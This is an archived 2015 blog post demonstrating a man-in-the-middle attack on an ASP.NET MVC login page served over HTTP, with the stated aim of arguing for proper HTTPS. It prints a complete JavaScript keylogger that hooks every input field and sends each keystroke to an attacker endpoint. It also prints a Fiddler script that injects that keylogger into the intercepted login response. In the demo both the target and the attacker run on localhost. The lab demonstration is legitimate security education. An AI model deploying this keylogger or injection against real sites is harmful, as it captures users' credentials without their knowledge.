# Stealing Credentials On Http Login Form in ASP.NET MVC

- **Blog:** Honey Vig Web Developer Ajax,Jquery, ASP, PHP, dotNET
- **Published:** 2015-09-16T01:11:00.000-07:00
- **Last updated:** 2015-09-21T01:12:24.624-07:00
- **Labels:** .NET, asp.net, HttpOnly Login, Login Http, mvc, MVC5, MVC6, Security, Security in MVC, Steal Credentials
- **Original article:** [https://honeyvig.blogspot.com/2015/09/stealing-credentials-on-http-login-form.html](https://honeyvig.blogspot.com/2015/09/stealing-credentials-on-http-login-form.html)
- **Blogger post ID:** `716804693459014028`

---

In today's blog post, I will be discussing how login form on Http can be risky in an ASP.NET MVC application.

##
Http Login Form Risk

On so many websites, the account login page is on Http instead of Https.
 What those people say is that once you post the password, it's Https
and thus encrypted and secure. However loading the login page on Http is
 itself inherently insecure.

So today we will be discussing an attack on how such a site can be compromised.

For this attack, we will be using a script from John Leitch. This a
javascript which attaches a key press event with all the elements in the
 page and sends an HTTP request on each keypress event. I have modified
the script with few changes in order to make it work on my machine.

```text
var destination = null;

var useClone = false;

var cloneSource = null;

var cloneDelay = 1000;

function hookInputs() {

   var frame = document.getElementById('overlayFrame');

   var iframe = '<iframe id="frameContainer"
   style="display:none;"></iframe>';

  var sourceDoc = useClone ? frame.contentDocument : document;

   var html =
   sourceDoc.getElementsByTagName('html')[0].innerHTML;

   html =
   html.replace(/<body([^>]*)>/i, '<body $1>' + iframe);

   html = html.replace(/<input/gi,
  '<input onkeypress="relayKeyPress(event)" ');

   document.clear();

   document.write(html);

}

window.onload = function () {

   if (destination == null) {

     alert('destination not set');

     return;

   }

   if (useClone) {

     if (cloneSource == null) {

       alert('cloneSource not set');

       return;

     }

     document.body.innerHTML +=

     '<iframe style="display:none;"
     id="overlayFrame" src="' +

     cloneSource + '"></iframe>';

     setTimeout("hookInputs()", cloneDelay);

   }

   else

     hookInputs();

};

var l = Math.random().toString().substring(2);

function relayKeyPress(e) {

   var fc = document.getElementById("frameContainer");

   var x = String.fromCharCode(e.keyCode);

   var y = String.fromCharCode(e.which);

   var k = e.keyCode ? x : y;

   var f = destination + escape(k) +
           (e.srcElement ? e.srcElement.id :
            e.target.id) + "," + l;

   fc.src = f;

};

```

Next, I created two applications: i) HttpLoginApplication and, ii)
HttpAttacker. The HttpAttacker simply serves the KeyLogger.js file which
 contains the script mentioned above. The HttpLoginApplication has a
simple login page with username and password fields, which is served on
Http.

Next, I installed Fiddler to intercept and modify the Login page being
served on Http. In Fiddler, there is a Fiddler Scripts tab which
provides us a lot of functionality to intercept the traffic and modify
if needed ;)

Inside Fiddler Scripts tab, there is a method named: **OnBeforeResponse(oSession: Session)**.
 Inside the method I simply intercept the response related to the login
page for HttpLoginApplication website and I inject my attacker's key
logger script (Ref: Troy Hunt) like this:

```text
if(oSession.HostnameIs("localhost:55456")
&& oSession.PathAndQuery=="/Account/Login")

{

   oSession.utilDecodeResponse();

   var oBody =
   System.Text.Encoding.UTF8.GetString(
   oSession.responseBodyBytes);

    oBody = oBody.Replace(
   "/body","<script type=\"text/javascript\" 
 src=\"http://localhost:57190/Scripts/KeyLogger.js\"></script>
 <script type=\"text/javascript\">
 destination='http://localhost:57190/KeyLoger/?k='</script>");

    oSession.utilSetResponseBody(oBody);

 }

```

So now when I load the Account/Login page on my HttpLoginApplication, it
 loads Login page along with the KeyLogger.js.  The victim will not even
 easily notice that Keylogger.js has been loaded.

As a result of this, when the user types in the username and password -
with each key press event, an Http Request is generated to the
HttpAttacker application.

The attacker can log all these requests and then related them together
to easily find the user's credentials.As you can see in the snapshot
above, I can see what the user typed and in what field he is typing in.

###
Conclusion

So we saw how loading login page on Http can be risky. The example shown
 here is quite simplistic but this is feasible if you are able to
intercept the requests and act as man in the middle.

Many websites load their login page on Http and when the user submits,
the POST request is on Https. They implement SSL but not in the right
way which reduces the effectiveness of their security approach. So it's
very important to implement this properly.

For future updates to my weekly blog, please subscribe to my blog via
 the "Subscribe By Email" feature at the right

---

_Archived from the public Blogger feed. The original Blogger article remains the canonical source._
